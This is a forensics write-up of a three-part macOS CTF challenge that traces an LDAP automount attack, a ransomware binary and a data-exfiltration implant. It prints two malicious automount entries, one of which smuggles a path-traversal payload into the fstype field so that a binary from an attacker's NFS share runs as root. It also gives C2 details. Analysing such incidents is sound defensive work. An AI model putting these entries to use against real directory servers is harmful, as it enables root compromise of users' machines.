---
title: Rosetta I, II and III
lang: en
section: writeups
summary: 'macOS forensics in three parts: an LDAP automount attack, ransomware and an exfil implant.'
event: niteCTF 2026
discipline: Forensics
files_note: I don't have the original challenge files.
---

## Overview

Rosetta is a three-part forensics series built around one incident. Jonathan Whitfield, a sysadmin at Haldenbrook, reports that his Mac has gone unresponsive and files are missing from his home folder. We get two things to work with: a password-protected `rosetta.7z` holding three LDAP exports from the company’s directory server, and `evidence.E01`, a 64 GB image of Jonathan’s Mac.

The short version of what happened: someone logged into LDAP as a help-desk user, added two booby-trapped automount entries, and used a macOS autofs bug to get root code execution on the Mac. That dropped a ransomware binary, which in turn dropped a recon/exfil implant and a couple of persistence items, one of them a decoy.

| Part | Flag |
| --- | --- |
| Rosetta I (FIR) | `nite{m.ortiz_s.pierce_CVE-2026-84568_20261127083000Z_nfs/../../../home/k.novak/p}` |
| Rosetta II | `nite{h4ld3nbr00k@proton.me_/tmp/.session_dfa2_.com.apple.mdworker_FEEDFACF}` |
| Rosetta III | `nite{HaldenbrookExfil2026C2KeyData!!!_/etc/resolver/haldenbrook.internal_192.168.72.100:4444_1796834660_com.apple.diagnosticd}` |

## Rosetta I: the automount attack

Flag: `nite{m.ortiz_s.pierce_CVE-2026-84568_20261127083000Z_nfs/../../../home/k.novak/p}`

### Spotting the rogue entries

The question mentions an automount entry, so `haldenbrook-autohome.ldif` was the obvious place to start. That file is the `auto_home` map, which tells Macs where to mount each user’s network home folder. Almost every entry in it looks identical: created by `cn=admin` on 15 April 2026, pointing at `192.168.72.2:/export/home/<user>`. When everything is that uniform, the interesting entries are the ones that don’t fit, and two of them clearly didn’t:

```
dn: automountKey=k.novak,automountMapName=auto_home,...
automountInformation: -fstype=nfs,dev,rw,soft,intr 192.168.72.100:/export/c8x
creatorsName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp: 20261127083000Z

dn: automountKey=s.pierce,automountMapName=auto_home,...
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168.72.100:/tmp
creatorsName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp: 20261127083000Z
```

They point at a different server (`.100` instead of `.2`), they were created months later, the attributes are in a different order, and neither `k.novak` nor `s.pierce` exists as a user under `ou=People`. Both were created by `m.ortiz` at the same second, `20261127083000Z`, which gives us the account and the timestamp.

I did stop to ask whether `m.ortiz` was really the person behind this. Maria Ortiz is a Level 2 help-desk user, not an admin. But in OpenLDAP, `creatorsName` is filled in by the server from whoever is logged in, so a client can’t fake it. Her own entry also stores her password in plain base64 (`HelpDesk2026!`), so a stolen login is the likely story. Either way, hers is the account that made the change.

### Working out what the entries do

The `s.pierce` entry has `../` in its `fstype`, which is a strange thing to find in a filesystem type. That smelled like path traversal. When automountd mounts something, it runs a helper program named `/sbin/mount_<fstype>`. With this fstype, the helper path becomes `/sbin/mount_nfs/../../../home/k.novak/p`, which resolves to `/home/k.novak/p`.

That explains why there are two entries. `k.novak` mounts the attacker's NFS share at `/home/k.novak`, so the binary `p` sits there ready to run (the `dev` option strips the usual `nodev` protection). `s.pierce` is the trigger: as soon as anything looks up `/home/s.pierce`, automountd runs `p` as root. So the entry used for execution is `s.pierce`.

For the payload I first submitted only `../../../home/k.novak/p`, and it was rejected. Thinking about how the helper path is built, the whole `fstype` value is what gets glued onto `/sbin/mount_`, so the payload is `nfs/../../../home/k.novak/p`.

### Finding the CVE

Searching for a macOS autofs path traversal driven by a directory server leads straight to **CVE-2026-84568**. Its description fits exactly: an attacker who controls a network directory server can run code as root. It was fixed in macOS Sequoia 15.8, Tahoe 26.7 and Golden Gate 27. It was reported alongside CVE-2026-84570, but that one is the `dev`/Gatekeeper issue, not the traversal.

### Checking it against the Mac

At this point everything rested on the LDAP side, so I wanted the Mac to confirm it. `SystemVersion.plist` says the Mac runs **15.6.1**, so it was vulnerable. The unified logs (the `.tracev3` files under `/private/var/db/diagnostics`, which have to be LZ4-decompressed before you can search them) show automountd trying to launch `/sbin/mount_nfs/../../../home/k.novak/p` while resolving the key `s.pierce` on 9 December. This confirms both the entry and the payload.

The logs also contain similar failures for `/home/arp/p` and `/home/c8a/p` a few days earlier, against different LDAP servers. Those look like the challenge author's test runs, so I ignored them.

## Rosetta II: the ransomware

Flag: `nite{h4ld3nbr00k@proton.me_/tmp/.session_dfa2_.com.apple.mdworker_FEEDFACF}`

### The ransom note and the email

The description says a ransom note popped up on Jonathan’s screen. On macOS that usually means something called `osascript` to open Terminal or a dialog, so I looked in the usual temp locations for scripts. `/private/tmp/companion_helper` was exactly that: a short bash script holding a `KEY`, an `IV` and a hex `CT`, which it decrypts with AES-256-CBC and prints in a new Terminal window. Decrypting it by hand gives the note:

```
Your files have been encrypted.
Send 2.5 BTC to bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh
Contact h4ld3nbr00k@proton.me with proof of payment ...
```

That gives the email, `h4ld3nbr00k@proton.me`.

### Finding the real ransomware

The first suspicious thing you notice on the Desktop is `SystemUpdate.app`, and its executable has a persistence folder at `~/Library/Application Support/com.apple.systemupdate`. I assumed that was the ransomware and submitted `com.apple.systemupdate` as the persistence directory. It was wrong, and that was the key lesson of this part.

The `p` binary from part I ran from the attacker's NFS share, so it never landed on disk. To see what actually happened, I needed a timeline of file activity. macOS keeps one in `/.fseventsd`: gzipped logs of every file creation, deletion and rename, with ever-increasing event IDs. Sorting the events by ID in the last attack run (9 December, 16:44–16:49) told a very different story:

| Event ID | Path | What happened |
| --- | --- | --- |
| 919fa | `~/Library/Application Support/.com.apple.mdworker` | folder created |
| 919fd | `…/.com.apple.mdworker/mdworker` | file created |
| 91a00 | `~/Library/LaunchAgents/com.apple.mdworker.plist` | file created |
| 91a0c | `/private/tmp/companion_helper` | file created |
| 91a53 | `~/Desktop/SystemUpdate.app/…/SystemUpdate` | file created |
| 91a77 | `/private/var/tmp/.diagnosticd` | file created |
| 94a5b | `~/Documents/…` (original files) | deleted |
| 94a6a | `/private/tmp/.session_dfa2` | created, written, deleted |
| 980f6 | `…/Application Support/com.apple.systemupdate` | folder created |

A hidden `.com.apple.mdworker` folder shows up before anything else, and everything I’d already found comes after it. Running `strings` on `mdworker` settled it: it contains the ransom text, the template for `companion_helper`, the `helper_cache` naming used for encrypted files, and `/tmp/.session_`. So `mdworker` is the ransomware and `SystemUpdate.app` is just something it drops. The persistence directory is `.com.apple.mdworker`, including the leading dot that hides it.

### Where the AES key went

The strings in `mdworker` hint at how the key is handled: `/dev/urandom`, `%02x%02x` and `/tmp/.session_`. That reads like “generate random bytes and write them to a file named `/tmp/.session_` plus four hex characters”. FSEvents backs this up: one `.session_` file appears right after the originals are deleted, and it is created, written and deleted almost instantly, which is how you’d expect a temporary key file to behave. In the final run it’s `.session_dfa2`. Earlier test runs left `796e`, `e62f` and `4942`, but those don’t belong to the attack whose results are still on disk.

I submitted the path the way the binary builds it: `/tmp/.session_dfa2`.

### The obfuscation key

Most of the interesting strings in both binaries don’t show up in `strings` because they’re encoded. Each binary keeps a blob of unreadable bytes at the start of `__TEXT,__const`. Disassembling the function that reads the blob (I used capstone) showed a simple loop, `out[i] = in[i] ^ key[i % 4]`, with the 4-byte key loaded from the last bytes of the same section: `fe ed fa cf`.

```python
k = bytes.fromhex('feedfacf')
dec = bytes(b ^ k[i % 4] for i, b in enumerate(blob))
# -> helper_cache, .bin, com.apple.mdworker, 192.168.72.100, /var/tmp/.diag ...
```

The binaries also contain some 32-character strings that look like keys, such as `HaldenbrockIncident2026DataKey!!`. Those are AES keys, not the obfuscation key, so the answer is `FEEDFACF`.

## Rosetta III: the SystemUpdate implant

Flag: `nite{HaldenbrookExfil2026C2KeyData!!!_/etc/resolver/haldenbrook.internal_192.168.72.100:4444_1796834660_com.apple.diagnosticd}`

The "second application bundle" is the `SystemUpdate.app` that the ransomware dropped in part II. Its strings are XOR-encoded with the same `FEEDFACF` key, so I already had most of what it says.

### The exfil key

The implant’s imports already sketch out what it does: `CCCrypt` (Apple’s crypto API), `connect` and `send`. So it encrypts something and sends it over the network. Right after the XOR blob in `__TEXT,__const`, two values sit in plain sight, and the code loads them together:

```
HaldenbrookExfil2026C2KeyData!!!      <- 32 bytes, an AES-256 key
aabbccddeeff00112233445566778899      <- 16 bytes, the IV
```

A 32-byte key next to a 16-byte IV is exactly the shape AES-256-CBC wants, and the name says “Exfil” and “C2”. The key is `HaldenbrookExfil2026C2KeyData!!!`. It’s easy to mix it up with `HaldenbrockIncident2026DataKey!!` from `mdworker`, but that one only decrypts the ransom note.

### The DNS hijack

Two plain strings gave this one away: `/etc/resolver/` and `nameserver %s`. On macOS, a file in `/etc/resolver/` named after a domain sends every lookup for that domain to whatever nameserver the file lists. The decoded strings include `haldenbrook.internal`, and the file is on disk:

```
/private/etc/resolver/haldenbrook.internal
nameserver 192.168.72.100
```

So every lookup for the company’s internal domain now goes to the attacker’s machine. The path is `/etc/resolver/haldenbrook.internal` (`/etc` is just a link to `/private/etc`).

### The exfil endpoint

The IP was almost certainly `192.168.72.100`, the same box that served the NFS payload, but I needed the port. I mapped each call stub to its import name, found the function that calls `socket` and `connect`, and followed where its port comes from. It reads the port from a field of an object (and converts it with `htons`), and that object is set up in `main`:

```
sub  x1, x29, #0xe0      ; first decoded string = "192.168.72.100"
mov  w2, #0x115c         ; 0x115c = 4444
bl   0x100002170         ; set up the C2 client
```

The endpoint is `192.168.72.100:4444`.

### Catching the timestomp

The question says the bundle was timestomped, so the obvious timestamps were going to lie. APFS keeps several timestamps per file, and an attacker using `touch` can only rewrite some of them. Comparing them across the bundle made the forgery obvious:

| Item | Created / modified | Inode changed (ctime) |
| --- | --- | --- |
| `SystemUpdate.app` | 2026-10-20 12:00:00 | 2026-12-09 16:44:20.328 |
| `Contents` | 2026-10-20 12:00:00 | 2026-12-09 16:44:20.328 |
| `Contents/MacOS/SystemUpdate` | 2026-10-20 12:01:00 | 2026-12-09 16:44:20.328 |
| `Contents/MacOS` | 2026-12-09 16:44:20.295 | 2026-12-09 16:44:20.323 |
| `Contents/Info.plist` | 2026-12-09 16:44:20.306 | 2026-12-09 16:44:20.306 |

The round October dates are the fake ones. Real file activity never lands on exactly 12:00:00. ctime can’t be set from user space, and it says 9 December. The files the attacker forgot to backdate (`MacOS`, `Info.plist`, `CodeResources`) say the same thing, and FSEvents logged the bundle being created in that same run. The real creation time is 2026-12-09 16:44:20 UTC, or `1796834660` as an epoch.

### The decoy LaunchAgent

The description warns that not every persistence mechanism is what it appears to be, so I read every item in `~/Library/LaunchAgents` instead of trusting their names:

| Label | What it runs | What it actually does |
| --- | --- | --- |
| `com.apple.mdworker` | `.com.apple.mdworker/mdworker` | the ransomware from part II |
| `com.apple.systemupdate` | `com.apple.systemupdate/SystemUpdate` | this implant: recon, C2, exfil |
| `com.apple.diagnosticd` | `/bin/bash /var/tmp/.diagnosticd` | dumps hardware info to `/var/tmp/.diag` every hour |

All three borrow Apple-style names, but only two of them do anything harmful. `com.apple.diagnosticd` runs a tiny bash loop that calls `system_profiler` and appends the output to a log. It never touches the network or launches a payload. It’s there to look like persistence and soak up an analyst’s time, which makes `com.apple.diagnosticd` the decoy.

## What tripped me up

Looking back, the wrong answers I submitted came down to a few habits worth remembering for next time.

I trusted the first suspicious thing I found. `SystemUpdate.app` sits on the Desktop and has an obvious persistence folder, so I took it for the ransomware. It was only once I built a timeline from FSEvents that the hidden `mdworker` showed up as the thing that dropped everything else. Ordering events by time is often what separates the root cause from its side effects.

I answered with part of a value instead of all of it. For the traversal payload I submitted only the `../../../home/k.novak/p` part, when the vulnerable code glues the whole `fstype` onto `/sbin/mount_`. Thinking about how the program actually uses the input gives the right boundary.

The image also holds traces of several earlier test runs: other LDAP servers, other `/home/*/p` paths, other `.session_*` files. Anchoring on the final run, the one whose artifacts still exist on disk, kept me from picking up the wrong values.

Finally, the binaries are full of things that look like keys. Each 32-byte ASCII string turned out to be an AES key for one specific job, and the obfuscation key was a 4-byte XOR value. Following the code that actually uses each constant is the only reliable way to tell them apart.
